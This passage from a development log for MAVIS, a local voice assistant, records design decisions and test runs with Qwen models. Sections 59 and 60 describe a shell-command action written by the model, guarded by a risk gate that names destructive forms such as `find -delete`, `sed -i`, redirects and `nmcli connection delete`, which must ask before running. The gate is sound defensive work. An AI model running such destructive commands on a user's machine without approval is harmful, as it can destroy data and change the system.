  - While a question is open, the model sees it as a live fact ("You just asked the user: …") and gains `confirm` and `cancel`. The planner sends the answer to the gate as a `Confirmation` event.
  - The gate no longer reads speech at all. Gone: `is_affirmative` and its word lists, and `repeats_request`.
  - High-risk actions (score 8+) are asked twice, the second time saying they can't be undone, which the user agreed to on 2026-11-23. That replaces needing the phrase "yes, administrator".
  - A tap answers an ordinary question, never a high-risk one.
- **System changes.** `system_changes <days>` and `update_details` call the Sentinel's answers directly.
  - Gone: `is_change_question`, `is_update_question` and their grammars, including the one-misheard-word allowance from §41.
  - Pending changes still lead a reply unasked.
- **Stop.** `stop` goes quiet, or pauses media when MAVIS is silent. Gone: `is_stop_request`.
- **Looking back.** `look_back <days>` answers again, this time with that stretch of memory in front of the model. Gone: `parse_time_reference` ("yesterday", "this week").
- **Facts about the user.** `remember <fact>` stores at recall importance 9, but only if most of the fact's words are the user's own.
  - Gone: `SELF_FACT_MARKERS` ("my name is", "I like"…) and the question-word list in importance scoring. A trailing "?" still marks a question.
- **Undo** was already an action.

### Also removed
- **Matchers and tables:** `SYSTEM_INTENTS`, `WHOLE_REQUESTS`, `match_system_intent`, `match_action_intent`, `level_request`, `whole_request`, `window_request`, `close_request` and its variants, `close_focused`, `link_request`, `opened_app`, `request_body`, `find_verb`, `is_undo_request` and `number_word`. `close <app>` and `fullscreen` are now built directly from the target (`close_app`, `fullscreen_plan`), still never closing MAVIS's own windows.
- **Pre-model checks:** the meta-question deflection and its phrases, and the canned "Yes?" for the wake name alone. The model answers both.
- **The confidence bypass for commands** (`heard_as_command`). Unclear transcripts are now dropped unless a question is open.
- **Reply filters:** `ACTION_CLAIM` / `CANT_DO` and `GENERIC_OFFER` in the worker. With DO/SAY, acting is structural, so a reply that claims an action is a prompt failure to fix, not to paper over. The instructions no longer quote example phrases. Name removal keeps only the comma and sentence-start cases, with no word list.
- **Real names in tests and comments.** Real app, song, site and package names were replaced with invented ones (Webby, Filey, termy, Snapkeep, "Sunbeam by The Band", alphawm…). Tests still contain sentences, because a test needs an input, but none is a real one from the user's sessions.

### What stays, and why
- **Safety lists** in `risk.rs`: dangerous commands and destructive or elevated tokens. They judge what would run, not what was said. Step 2 turns refusals into warn-and-ask.
- **Plumbing:**
  - stopwords for memory search;
  - filler words in app-name matching;
  - the media-search small words;
  - the address and misheard forms of "MAVIS";
  - freedesktop category names;
  - code file extensions.

  None of these interprets the user's request.

### Costs
- **More rests on the model.** A small model will sometimes misjudge yes and no. The gate still holds the action, and saying nothing lets it lapse.
- **One-word questions get no help.** Mishearings like "vision" for "recent" are now the model's problem, not a code allowance.
- **Replies can claim actions again.** Rule 14 and the DO grammar are the only guard against a reply like "Done!" now.

**Evidence:**
- **Proven** (277 tests):
  - `DO confirm` reaches the gate.
  - An open question adds `confirm` and `cancel` and shows the question to the model.
  - High-risk actions are asked twice, and taps don't answer them.
  - `system_changes` and `update_details` answer from the record.
  - `stop` stays silent.
  - `close_app` spares MAVIS's own window.
  - `remember` refuses facts that weren't said.
  - Clippy is unchanged. Ruff is clean. The grammar compiles.
- **Not run on hardware.**


## 47. No test history in the code

**Decision:** Comments, docstrings and test data in `mavis_core` and `mavis_worker` describe what the code does and why, not the run that taught it. Dates, run and log references, `§` numbers, quoted transcripts, the user's own names and packages from their updates were removed. Old changelog headers at the top of `main.rs` and `executor.rs` were removed too. That history stays here, in `CHANGELOG.md` and in git.

**Kept:** the example pacman, dpkg and dnf lines in `sentinel/packages.rs`. They document file formats.

**Second pass (2026-11-25):** a check of the comments found more that §47 had missed. These were quoted transcripts and model outputs, a file name read out in a session, and app names from the development machine, in `executor.rs`, `planner.rs`, `recall.rs`, `context_engine.rs`, `prompts.py`, `inference/engine.py` and `stt/engine.py`. They're rewritten the same way.

**Evidence:**
- **Proven:** 275 + 277 tests pass. Clippy matches HEAD. Ruff is clean.
- **Reasoned:** this changes comments and test data only, so behaviour is unchanged.


## 48. The vision for MAVIS

**What MAVIS is:** an intelligent desktop companion that runs on the user's own machine. It isn't a browser chatbot or a scripted assistant. It understands whatever the user asks, however they say it, and does it.

**Decisions:**
- **The model understands; code checks and acts.** Phrase lists, sample sentences, run logs and pre-written replies never decide what MAVIS does or says.
- **MAVIS speaks in its own words.** Actions report what happened; the model says it.
- **It holds a conversation** over many turns, and keeps what matters for later.
- **It learns from use:** the owner's confirmed actions, stated facts and daily patterns. What it learns is data that can be read out and deleted, never code, and never leaves the machine.
- **It can attempt anything the user asks,** including multi-step tasks and building projects from documents, within the safety rules.
- **Owner-only actions** are anything that changes the system: root, software, system settings, users and services, anything irreversible, session actions and deleting files. Everyday actions are open to anyone. Locking the screen is open to anyone.
- **Voice and face confirm the owner.** Both are enrolled during installation.
  - Voice is checked in whatever is said at the time.
  - The face scan runs silently, with no camera window, only at owner-only moments.
  - The camera light is never hidden. Frames are discarded at once.
  - Only templates are stored, locally. The fallback is `pkexec`.
- **It's for every machine,** from an old laptop to a high-end one. Models are chosen to fit the hardware. It's local by default; cloud help is optional and off unless the user turns it on.
- **One install script, built last,** sets everything up.
- **Fixes improve the ability behind a problem,** not the one case that failed. Run history goes here, never in code.

**Why:** assistants that follow scripts only work for the sentences they were written for. MAVIS should work for the person using it.

**Evidence:**
- **Reasoned:** this records the direction agreed with the project owner. Each step is proven on hardware as it's built.


## 49. MAVIS says it in its own words

**Problem:** every action came with a sentence written in code, like "Volume 40%.", "Closed Surfy.", "I couldn't find an app called …", "Sorry, that didn't work: …". MAVIS understood through the model but answered in lines written in advance.

**Decision:**
- **The model says what it's doing.** It answers `DO <action> | <words>`, and the words are whatever it chooses to say as it acts. The grammar requires them. Free-text arguments stop before the `|`.
- **Actions report facts, not sentences.** When a request can't be done as asked, the code produces the fact of what happened, and the model tells it in its own words. Examples: the app isn't open, several apps fit, the level is out of range, or the model named something never said. The fact reaches the model as a `result`, and new rule 19 tells it to report briefly and keep names exact.
- **Failures are told the same way.** When an action fails, the executor stops the words and reports the error, and the planner hands the reason to the model. Undo's outcome is told the same way once it's known.
- **Media notes:** playing falls back to a search page, an app can't search inside itself, or nothing is found. Each is a note on the plan that the model tells, in place of the words it chose before knowing.
- **Removed:** the `says` column of the action catalogue, every fixed reply in the planner's action paths, the media sentences and the executor's `failure_line`.

**Still fixed text, for step 1's next parts:** the Sentinel's answers, the permission gate's questions, "didn't catch that", the microphone warnings, and the line used when the model itself fails.

**Evidence:**
- **Proven** (275 + 277 tests):
  - Successful actions carry the model's words.
  - Refused choices reach the model as a result, never as a fixed sentence.
  - A failed action's reason goes back to the model.
  - Undo isn't spoken over.
  - Session actions speak first.
  - Clippy is unchanged. Ruff is clean. The grammar compiles.
- **Reasoned:** a failure or a deviation costs one more short model call. Success costs nothing extra, because the words come in the same call that chose the action.
- **Not run on hardware.**


## 50. The rest of MAVIS's voice, and its name, through the model

**Problem:** after §49, some sentences were still written in code:
- the permission gate's "Shall I …? It …", "This can't be undone. Are you sure…", "Cancelled." and "This one needs a spoken answer.";
- the Sentinel's answers;
- "Sorry, I didn't catch that.";
- the microphone warning.

And the user's name was learned from fixed sentence patterns ("my name is …", "call me …").

**Decision:**
- **A new `Tell` event.** Any part of MAVIS can hand the planner a fact (`{"fact": …}`), and the model tells it as a `result`.
  - The gate's questions are facts like "Ask the user whether you should run X, since it Y". Refusals and cancellations are told the same way.
  - "Didn't catch that" is a fact that includes what it sounded like. The mic warning is a fact too.
- **The Sentinel's record is a fact, not a sentence.** Answers to "what changed?" go to the model as "From the system's record: …". Pending changes reach the model as `news` with the request, and rule 20 says to tell them first, keeping names and numbers exact.
- **The waiting fact describes the question** ("You just asked the user whether you should …"), not a sentence MAVIS said.
- **Names through the model.** A new `user_name <name>` action, for when the user gives their name or what to call them. It's stored only if that word was actually said; otherwise the model is told to ask. The pattern matcher in `context_engine.rs` is removed.

**Kept, deliberately:** two lines are still written in code, because they're said when the worker that runs the model has failed, so there is no model to ask. These are the hearing-failure lines in `main.rs` and the worker-error line in the planner.

**Evidence:**
- **Proven** (277 + 279 tests):
  - Gate questions, second asks, refusals and tap refusals reach the model as facts.
  - The Sentinel's answers and news reach the model with the record intact.
  - A `Tell` produces a model request and never a fixed sentence.
  - A name is stored only as said.
  - Clippy is unchanged.
- **Reasoned:** each told fact costs one short model call. Questions and warnings are rare, so speed is unaffected in ordinary use.
- **Not run on hardware.**


## 51. Holding a long conversation

**Problem:** MAVIS saw the last three exchanges, with MAVIS's lines and the user's mixed into the system prompt as notes, plus a line quoting up to five older things the user said. That was a limit of Phi-3-mini's 4,096-token context, and its habit of copying its own earlier replies. A conversation of any length was lost.

**Decision:**
- **Qwen2.5-3B-Instruct is the default model,** with a 16,384-token context, the whole model on the graphics card.
  - If the full offload doesn't fit, the worker retries with 20 layers on the card.
  - The context is capped at what a model was trained for (Phi-3 mini 4,096, TinyLlama 2,048), so the fallbacks still work.
- **The conversation goes in as real turns.** User and assistant messages come before the current one, not notes in the system prompt. The echo check stays: a "user" turn that repeats MAVIS's last reply is the mic hearing MAVIS.
- **The core sends everything in the event ring,** and the worker keeps as much as fits the model's context, newest first. The oldest turns are dropped only when they don't fit, so a bigger model on a bigger machine sees more.
- **Older turns are summarised, not dropped.** Turns leaving the ring are kept as "User: …" / "MAVIS: …" lines.
  - Once eight are waiting, after a reply, the model folds them into a running summary.
  - The summary, plus any lines not yet folded in, goes to the model as what came earlier.
  - Summaries never go through the reply clean-up, are never spoken, and a failed one is retried later.
  - A restart starts a new conversation. Facts the user told MAVIS are kept in their own stores.

**Evidence:**
- **Proven:**
  - 276 + 278 tests pass. Clippy is unchanged. Ruff is clean.
  - Turns leaving the ring are kept, sent to be summarised once enough wait, one request at a time, and folded in when the summary comes back.
  - Checked directly in Python: the message builder makes alternating turns and drops the echo, and the fitting drops the oldest turns first and keeps the conversation starting with the user.
- **Measured** (sizes): Qwen2.5-3B Q4_K_M is about 2 GB. Its key-value cache is about 36 KB per token, so about 0.6 GB at 16,384 tokens.
- **Not run on hardware.** It needs the Qwen download.


## 52. The first Qwen run (2026-11-27)

**What happened** (four minutes, Sentinel off):
- **Speed was good:** the first token came in 0.1–0.5 s and replies took under a second.
- **Replies turned into narration and echoes.**
  - The words after a DO came out as descriptions of the action: "setting the volume to 40", "switching to workspace 3".
  - With those in the conversation as MAVIS's turns, later answers copied the pattern. One reply was "| asking what you see". "What's my name?" got "what's your name?" back, and the answer came one turn late.
  - One SAY carried an action inside it: "volume up | turning the volume up a step" was spoken aloud.
- **Questions were acted on.**
  - "What's my volume at?" set the volume to 100.
  - "Are you online?" chose to open a made-up website. Grounding refused it, so nothing opened.
- **"What am I looking at?"** picked `look_back`, misled by the name, and the answer said MAVIS couldn't see the screen, even though the focused window is among its facts.
- **"What changed recently?"** couldn't be answered, because the Sentinel wasn't switched on for the run (`MAVIS_SENTINEL=1`).
- **Not reached:** asking first, a long conversation, the summary, media.

**Decision** (the abilities behind these, not the sentences):
- **MAVIS's turns go to the model in its own answer form.** "DO volume_set 40 | Done." or "SAY …", instead of bare words. The model sees what it did and what it said, so its history no longer teaches narration. The planner sends the action line with each plan (`did`).
- **Every reply is held to the DO/SAY form,** including results and memory answers, which allow only SAY. Spoken text can't contain the `|` that ends an action, so an action can't be read aloud.
- **The words after a DO** are one short sentence to the user in MAVIS's own voice, never a description of the action.
- **The question rule is plainer:** a question is answered from the facts and changes nothing, even when an action could change what it asks about.
- **`look_back` is now `user_history`,** described as being for questions about what the user did in the past.
- **Acting calls use temperature 0.3** (was 0.4) for steadier choices.

**Evidence:**
- **Proven:** 277 + 279 tests pass. The turn form is tested. Both grammars compile. Clippy is unchanged. Ruff is clean.
- **Reasoned:** the echoes and narration followed from MAVIS's own narrated turns in the conversation, and appeared only after them.
- **Not yet run again on hardware.**


## 53. Acting through Qwen's own tool calls

**Problem:** the second Qwen run (2026-11-27, three minutes) was worse than the first.
- **Almost every reply was a fragment.** "What is my name?" got "your name." six times. "What changed on my system?" got the words "system_changes 1." spoken aloud. "What am I looking at?" got "what am I looking at."
- **Only the plain reply calls were fluent.** These are the ones without the action menu, like "I didn't catch that. Could you please say it again?"
- **The Sentinel was off again** (the log says `Sentinel: disabled`).

**Cause:** the DO/SAY format. With an action menu and "DO …" / "SAY …" to write, a 3B model treats its answer as a command language. "SAY your name." reads as an order, and when it meant to act, it wrote the action after SAY. §52 made MAVIS's history match that format, which made the habit stronger. The format was ours, not one the model learned.

**Decision:**
- **Use the format Qwen was trained on.** The actions go into the system prompt as function signatures in `<tools>`, written exactly as Qwen's chat template writes them. The model either replies in plain words or writes one `<tool_call>{"name": …, "arguments": …}</tool_call>`.
- **The grammar still holds every call to the catalogue and to the right kinds.** A level is 0–100, an app is an installed app, a site is a domain. Replies can't contain `<`. Calls with no menu (results, memory answers) allow only a reply.
- **What happened is told after the action, not before.** A plan ends with a `tell` step, reached only if every step before it worked. The executor hands its fact ("Done: volume_set 40", or a note such as "only the search page opened") to the planner, and the model says it in its own words. A failure stops the plan and is told instead. Actions that need a yes are told only once they've actually run. For session actions, the tell comes first.
- **MAVIS's history keeps tool calls as tool calls,** and its replies as plain words. That is the shape Qwen expects.
- **Removed:** DO/SAY and its words (§44's form, §49's `DO … | words`, §52's turn form). The checks, grounding, risk gate and catalogue from §44 all stay.

**Evidence:**
- **Proven:**
  - 278 + 280 tests pass, including the new tell step and the executor handing it on. Clippy is unchanged. Ruff is clean.
  - Both grammars compile with llama-cpp-python. Calls read back to the planner's form, for example "volume_set 40" and "play sunbeam on tube".
- **Reasoned:** an action now costs a second, short model call for its reply. In both runs that took 0.25–0.5 s, and it starts while the action runs.
- **Not run on hardware yet.**


## 54. The third Qwen run (2026-11-28)

**What happened** (three minutes, Sentinel on, music playing):
- **Replies were full sentences.** "What's my name?" → "Your name is Manav." The fragments from §53's run were gone.
- **Every tool call was cut off and read aloud.** "Close the music" and "pause the music" each spoke "<tool_call>". The engine stops a reply early at its first line break, to save time on speech, and a tool call has a line break straight after `<tool_call>`.
- **Asked about recent changes, MAVIS said "Let me check the last few days" and checked nothing.** The tool prompt told it to answer every question in words, which also ruled out the functions that look things up to answer questions.
- **It heard itself.** The end of that sentence came back through the mic as "Let me check the last one". The echo check only knew exact matches, so it went to the model as the user. The input was clipping (1.26× full scale), which makes speaker bleed worse.
- **From there it repeated the same sentence** to "repeat that", to a request to say something again, and to "What am I looking at?".
- **"Yeah, sure, last morning" (confidence 0.54)** was treated as unclear.

**Decision:**
- **A tool call is never cut short.** Early stopping applies only to spoken replies, not to output that starts with `<`. A call that still can't be read is never spoken. A summary (raw) is read to its end too. It had also been cut at its first line.
- **No stock lines for empty output.** An empty reply says nothing. "I'm here." and "I didn't understand that." are removed.
- **Looking up is separate from changing.** Functions are called for things the user asks to have done, and for questions only a lookup function can answer (`system_changes`, `update_details`, `user_history`, which are now described as lookups). A question about something a function could change is still answered from the facts. MAVIS must never say it will check without calling the function.
- **The echo check knows misheard repeats.** A transcript of four or more words, at least 80% of them words MAVIS just said, in order, counts as its own voice.
- **Small hold-back on repeats.** The model now looks back 256 tokens and a repeat is held back slightly (penalty 1.1), enough to reach its own last reply without bending names copied from the user.
- **"Didn't catch that" below confidence 0.5** (was 0.55).

**Evidence:**
- **Proven:**
  - 280 + 282 tests pass, including the misheard echo. Clippy is unchanged. Ruff is clean.
  - The engine was run against a scripted model. A tool call split across lines is read whole. A broken call is neither spoken nor replaced by a stock line. A raw summary keeps all its lines.
- **Not run on hardware yet.**


## 55. The fourth Qwen run (2026-11-28): facts, speed and hearing

**What happened** (90 seconds; reported as slow, imprecise, and missing what was said):
- **MAVIS knew almost nothing about the desktop.** With `MAVIS_PROMPT_DEBUG`, the prompt showed the date and time and nothing else. The windows and the volume were behind `MAVIS_CONTEXT_ACTIVE_WINDOW`, an environment variable that wasn't set for the run. "What's my volume at?" got "Your volume is at 50%", which was made up, and "It's not at 50%" couldn't be answered.
- **A result was answered as the user's question.** The mic warning was handed over as a fact beside the conversation, and the model answered the last thing the user had asked, saying the volume again.
- **About 4–5 seconds a reply:**
  - Speech recognition took about 2 s for 2.6 s of speech, with a 5-wide beam and a long initial prompt of app names and sample sentences.
  - The model's first token took 1.2 s on every call with actions. Reply calls took 0.14 s. The tool list (about 2,400 tokens) was processed afresh each time, because reply calls used a different system prompt and threw away the cache of it.
- **Half of what was said went unheard.** The capture level was 0.4, which I suggested after the last run, and that was a mistake: speech peaked at 0.08–0.16 against a 0.075 start threshold. One request was cut off mid-word, and the too-quiet warning fired. The clipping in the last run came from MAVIS's own voice through the speakers, not from the user at 0.5.
- **The clipboard was still read by a phrase list** ("clipboard", "copied", "paste", …), and Whisper's prompt held sample sentences.

**Decision:**
- **Switches live in `config/config.toml`,** not in variables that have to be set every run. `[context] active_window` (on as shipped), `clipboard`, `calendar` and `browser` (off), and `[sentinel] enabled` (on). Everything stays local. A variable still overrides a switch for one run.
- **Volume and brightness are always facts.** They aren't private.
- **The clipboard is a lookup action,** `clipboard`, for when the user asks about what they copied, and it is still behind its switch. The phrase list is removed.
- **A told fact is the last message,** in brackets, marked as not from the user, after the conversation, so it's what gets answered. Rule 19 says what a bracketed message is. The worker never merges the current message into the turn before it.
- **One system prompt for every call.** The worker keeps the last action list and sends the same system prompt with the tools for reply-only calls, which still allow only a reply. Warm-up primes that same prompt. The tool list is then cached across calls.
- **Faster speech recognition:** beam width 2 (was 5), app names capped at 250 characters, and the sample sentences replaced with "Talking to Mavis."
- **Mic at 0.5.**

**Evidence:**
- **Proven:**
  - 281 + 283 tests pass. Switches are read from the config and overridden by their variable, and told facts arrive as the last message.
  - Checked in Python: the message builder keeps the told fact as its own message after the conversation.
  - Clippy is unchanged. Ruff is clean.
- **Reasoned:**
  - Caching the tool list should save about 1 s on calls with actions.
  - The narrower beam and shorter prompt should save about half of speech recognition.
  - To be measured on hardware.


## 56. The fifth Qwen run (2026-11-28): copying itself

**What happened** (90 seconds):
- **Faster.** The model's first token came in 0.2–0.3 s; it had been 1.2 s, and the cached tool list explains the difference. Speech recognition still took 1–2 s.
- **The desktop facts were there.** The windows, the focused window and the volume ("Speaker volume is 100%") were all in the prompt.
- **Still wrong:**
  - "What song is playing?" had no way to be answered. The model said "I can't determine the current playback without pausing first", then "I paused to check…", without pausing anything.
  - That reply's shape came back for the following questions. "What's my volume at?", with the volume right there in the facts, got "I paused to check, but I didn't catch the volume level."
  - "What's my battery percentage?" couldn't be answered.
- **Two kinds of noise in every prompt:**
  - Day summaries from months ago, matched on a shared word ("volume"), as Working Memory.
  - Every message the user spoke carried a "[Voice]" prefix. That now clashes with rule 19, which says a message in brackets isn't from the user.

**Cause:** a 3B model takes the shape of its recent replies over the facts in front of it. With the whole ring in the prompt as turns, one bad reply became the template for the next.

**Decision:**
- **Only the last 8 turns go to the model as turns.** Older ones in the ring join the summary's waiting lines as short "User: … / MAVIS: …" notes, which give the content without a shape to copy. Summarising and the summary are as in §51.
- **Recall gives only facts the user asked MAVIS to keep** (`remember`, importance 9), as "The user told you: …". Old sentences and day summaries matched on a word are no longer added to ordinary turns. The past is looked up with `user_history`.
- **No "[Voice]" prefix.**
- **Battery is a fact,** with volume and brightness, read from `/sys/class/power_supply`.
- **What's playing is a lookup,** `now_playing`, read from the media player through `playerctl` (title, artist, player, playing or paused).

**Evidence:**
- **Proven:** 282 + 284 tests pass, including only the latest turns going in as turns. Clippy is unchanged.
- **Reasoned:** fewer turns means fewer patterns to copy, and the facts carry more weight. The summary still covers the conversation as a whole.
- **Not run on hardware yet.**


## 57. The sixth Qwen run (2026-11-28): what's playing

**What happened** (one minute):
- **`now_playing` was called and said nothing was playing,** while something was. `playerctl metadata` asks only the first player, and a player that has stopped answers with no title.
- **Replies ended with advice nobody asked for** ("check the volume or try pausing and resuming"). The next two replies copied that ending, one of them to a misheard question.
- **Speed held:** first tokens in 0.2–0.3 s once warm.

**Decision:**
- **`now_playing` asks every player** (`playerctl -l`) and reports each one that has a title, the playing ones first. When none reports a title, the fact says something may still be playing in a window that doesn't report it, so the open windows stay in play. When `playerctl` isn't installed, it says so.
- **Rule 5 also rules out suggesting things to try that weren't asked for.**

**Evidence:**
- **Proven:** 282 + 284 tests pass. Clippy is unchanged. Ruff is clean.
- **Not run on hardware.**


## 58. Media players without playerctl

**Problem:** `playerctl` wasn't installed on the development machine, and nothing said so. So "what's playing?" could never work, and pausing for MAVIS's voice did nothing. It was one more thing every user would have had to install.

**Decision:** MAVIS talks to media players over D-Bus itself (MPRIS), with `busctl`, which comes with systemd. All of this lives in `system/dbus.rs`:
- **Listing players:** players are found by their `org.mpris.MediaPlayer2.*` names.
- **What's playing:** each player's status and metadata (title and artists) are read.
- **Control:** play, pause, skip and back go to the player that's playing, or the first one.
- **MAVIS's own voice:** pausing for it, and resuming after, use the same calls.

`playerctl` is no longer used anywhere.

**Evidence:**
- **Proven:** 283 + 285 tests pass, including reading a player's metadata as busctl prints it. Clippy is unchanged.
- **Reasoned:** `busctl`'s list and property output follows systemd's documented format. This workspace has no session bus to try it on.
- **Not run on hardware.**


## 59. The open action: commands the model writes

**Problem:** every question about the computer needed its own code: one lookup for the volume, one for the battery, one for what's playing, and a hand-written fact for each. The user asked that MAVIS answer from its own intelligence, since nobody can write a lookup for everything people will ask. It should be a system-wide intelligence, not a bot.

**Decision:**
- **One new action, `run_command <command>`.** The model writes the command itself. It is used to find out anything the facts don't say, then answer from what the command printed, or to do something no other action does.
- **The output goes back to the model** (up to 1,500 bytes), which answers or acts again. A request gets at most three steps, so it can try another command when the first one fails or shows too little.
- **The gate decides, not a list of allowed questions:**
  - A command that only reads runs without asking (score 1). That means: its programs are known readers, nothing writes (`>`, `sed -i`, `find -delete`, `date -s` and so on), and there is no `$(…)` or backtick.
  - Anything else asks first, as before.
  - `sudo` is run as `pkexec`, so the system asks for the password, after "yes, administrator".
  - Irreversible commands are still refused.
- **Commands are stopped after 30 seconds** and get no input.
- **Removed:** the volume, brightness and battery facts given on every turn, the `now_playing` and clipboard lookups, and the `[context] clipboard` switch. In their place, every turn gets a fact naming the system and the tools installed, so the model knows which commands will work.
- **Prompt:** never guess anything about the computer; find out with a command. The tool grammar allows escaped quotes, so commands can contain them.

**Evidence:**
- **Proven:** 285 + 287 tests pass, including read-only commands running without asking, a command's output being answered from, and the step limit. Clippy is unchanged. Ruff is clean. The new grammar loads in llama.cpp.
- **Reasoned:** a 3B model writes common Linux commands well. Whether it picks good ones on its own, and how often it needs a second try, only a hardware run will show.
- **Not run on hardware.**


## 60. Easily undone settings don't ask

**Problem:** after §59, only commands that read ran without asking. Turning the volume down or Bluetooth on through a command would have waited for a yes. The user asked that small things like these never need approval.

**Decision:**
- **A second kind of command runs without asking (score 2):** one that only changes a setting that is easily undone and touches only the user's session.
  - Volume, mute and default device (`wpctl`, `pactl`, `amixer`).
  - Brightness (`brightnessctl`).
  - Bluetooth power and connecting devices (`bluetoothctl`).
  - Wi-Fi on or off, and joining or leaving networks already set up (`nmcli`).
  - Play, pause and skip (`playerctl`, or MPRIS over `busctl`).
  - Window manager actions (`niri msg action`, `hyprctl dispatch`), except closing windows, quitting and launching programs.
- **Such a command may also read,** but anything else in it, `sudo`, a `>` redirect or a substitution makes it ask as before.
- **`rfkill` is left out:** its name contains "kill", which the destructive check catches, and `bluetoothctl` and `nmcli` already do the same job.
- **Fixed on the way:** §59 counted any `nmcli connection …` or `nmcli device …` command as read-only, which would have let `nmcli connection delete` run without asking. nmcli now reads only when none of its changing words is present.

**Evidence:**
- **Proven:** 286 + 288 tests pass. A new test checks that the settings above run without asking, and that closing, launching, root, redirects and chained deletes still ask. Clippy is unchanged.
- **Not run on hardware.**


## 61. Qwen3-4B, and thinking when it chooses

**Problem:** the user wants MAVIS to reason and think, not just reply. Qwen2.5-3B answers in one pass with no room to work anything out. Questions that need reasoning, and tasks that need a plan, suffer most.

**Decision:**
- **The default model is Qwen3-4B (Q4_K_M, about 2.5 GB).** It uses the same chat and tool-call format as Qwen2.5, and it can think between `<think>` tags before answering.
- **The model chooses when to think.** It is offered one more function, `think` ("think it through before answering or acting, when the answer needs reasoning, working out, or a plan of several steps; not for small talk or a simple request"). There is no list in code of what deserves thought.
- **How a thought runs** (all in the worker's engine; the core never sees `think`):
  1. Every answer starts with an empty thought, which is how Qwen3 is told to answer straight away.
  2. If the model calls `think`, the engine opens a real thought instead and lets it run, with no grammar, up to 384 tokens.
  3. The thought is closed (cut short if it ran long) and the model answers or calls a function, now without `think` on offer.
- **The thought is logged and nothing else.** It is never spoken and never kept in the conversation, as Qwen recommends.
- **Sampling** follows Qwen's advice: top_k 20, top_p 0.8 when answering, and 0.95 with temperature 0.6 when thinking.
- **Context drops from 16384 to 8192 tokens.** Qwen3-4B's memory per token is four times Qwen2.5-3B's, so 16384 would need about 2.4 GB on top of the model, too much beside a desktop on a 6 GB card.
- **`[model] think = false`** turns thinking off, for slow machines. Other models never think.
- **Qwen3.5-4B** is newer, but its architecture needs a llama.cpp newer than many installed `llama-cpp-python` builds. It is left for the install script to offer.

**Evidence:**
- **Proven:** with a stand-in model, a `think` call leads to a thought prompt ending in `<think>`, stopping at `</think>`, and then an answer prompt that carries the thought and the grammar without `think`. The new grammar loads in llama.cpp. Ruff is clean.
- **Reasoned:** Qwen3-4B fits a 6 GB card with 8192 tokens of context: about 2.5 GB of weights plus about 1.2 GB for the context.
- **Not known yet:** whether the model calls `think` at sensible moments, how long its thoughts take on the RTX 4050, and whether Qwen3's tool calls behave like Qwen2.5's. The seventh run will show.


## 62. The seventh run (2026-11-29): Qwen3-4B, out of memory, and no calls

**Run:** about 90 seconds and six things said, on Qwen3-4B with 8192 tokens of context, before the worker crashed.

**What happened:**
1. **The graphics card filled up.** Qwen3-4B, its context cache and Kokoro together took the worker to 4.86 GB of the card's 5.68 GB. Every Kokoro sentence after the first failed with "CUDA out of memory" and was spoken by Piper instead, so the user heard two voices. Then llama.cpp itself hit a CUDA error and the worker died.
2. **No function was called.** "How many workspaces do I have open" was answered "I'll check the number of workspaces you have opened", although the facts listed all three workspaces. The same line came back for "How many?" and "Mavis.", and "I'll check which packages are open" followed. Nothing was checked.
3. **"Mavis" was heard as "movies"** twice. The reply went along with it ("I'm here to help with movies") and ended with an offer, which rule 5 forbids.
4. **First token in 0.2–0.5 s;** a 13-token reply took about 0.9 s.
5. **The clipboard was still read every two seconds** (the log showed its length), though nothing has used it since §59.

**Decisions:**
- **Smaller context cache:** flash attention, with keys and values kept at 8 bits. This halves the cache, about 0.6 GB at 8192 tokens.
- **One voice:**
  - Kokoro chooses where it runs when it loads. It uses the graphics card only if 2 GB are free (about 1 GB for itself, the rest left for the language model); otherwise it uses the processor.
  - If the card fills up later anyway, Kokoro moves to the processor and says the sentence again in the same voice.
  - Piper is used only if Kokoro can't load at all.
  - `[voice_out] device` can force "cuda" or "cpu".
- **The clipboard is gone from the platform layer.** No reader, no polling, nothing held in memory.
- **Hot word:** "Mavis" is passed to faster-whisper as a hot word, on top of the initial prompt. Versions before 1.0.2 don't take hot words and are left as they were.
- **The missing calls are checked before changing anything.** Two causes fit:
  - The model chose to talk. A 4B model answering without thinking, with about 40 functions on offer, might do that.
  - The grammar blocked it. If this model file marks `<tool_call>` as a control token, the grammar can't accept it as one token. Spelled out character by character, it is so unlikely that a reply always wins, and "I'll check…" is just what a model that wanted to call would say instead.

  A one-off script replays the run's prompts from the log four ways: free, under the grammar, with a call forced, and thinking. It shows which cause it is.

**Evidence:**
- **Measured:** memory use, the failures and the crash, from the run's log.
- **Proven:** 286 + 288 tests pass. Clippy is down to 25 warnings, as the unused clipboard code is gone. Ruff is clean.
- **Reasoned:** the smaller cache and the 2 GB rule keep both models on the card or put the voice on the processor.
- **Not known yet:** why no function was called.


## 63. Decide, then do

**Problem:** in the seventh run, Qwen3-4B said it would act instead of acting (§62). Its `think` function (§61) was never called either.

**Three checks**, one-off scripts run on the user's machine against the seventh run's system prompt. They are not kept in the repo.
1. **The grammar wasn't the cause.** `<tool_call>` is one ordinary token for this model, whether or not special tokens are parsed. On a clean prompt, the answer under the grammar was word for word the answer without it. When the model thought first, it got the workspace count right, which the run had missed.
2. **Three models, ten requests, one system prompt.**
   - Qwen2.5-3B scored 5 of 10. It called `suspend` for the battery and looked up system changes for memory use.
   - Qwen3-4B scored 8 of 10. Its two misses: "I'll turn the volume down to 30%. Let me set that for you." and a bare "pause".
   - Qwen3-4B-Instruct-2507 scored 6 of 10, and made up a battery level.
   - Qwen3-4B stays.
3. **Deciding first, 18 requests, two versions:**
   - **A** offered "function" or "words" (11 of 18). It leaned so far towards acting that "hi" stored a fact and "why is the sky blue" became a web search.
   - **B** offered "words", "function" or "think", with "think" kept to sums, dates and times, and plans (12 of 18). Every "function" decision led to the right call, including the two the model had missed before. Every "think" led to the right answer: 10:37 PM, 397.8, a week plan. Its misses were unnecessary thinking (slow but right: 3–9 s), plus "what's playing?" answered in words.
   - Each decision took 0.09–0.13 s.

**Decision:** B is built in.
- **Before each answer that may act,** a model that decides (Qwen3) is asked in one more message, never kept in the conversation, how to handle the request. A grammar allows one word: words, function, or think.
- **The answer follows the decision:**
  - **function:** a grammar that allows only a call.
  - **words:** a reply only.
  - **think:** a thought of up to 384 tokens, then a reply or a call.
- **`think = false`** leaves out the third choice.
- **No decision** where only a reply is possible (telling an outcome), and for other models.
- **The `think` function is removed** from the tool list.
- The decision is logged.

**Evidence:**
- **Measured:** the three checks above.
- **Proven:** with a stand-in model, each decision leads to its own grammar and prompt, a thought is carried into the answer, and a reply-only request makes one pass. Ruff is clean.
- **Not known yet:** how the decisions hold up with a conversation in view, and how often unnecessary thinking costs seconds in real use.


## 64. Review before the eighth run

The user asked for a review of everything since §59 before the next run. Found and fixed:

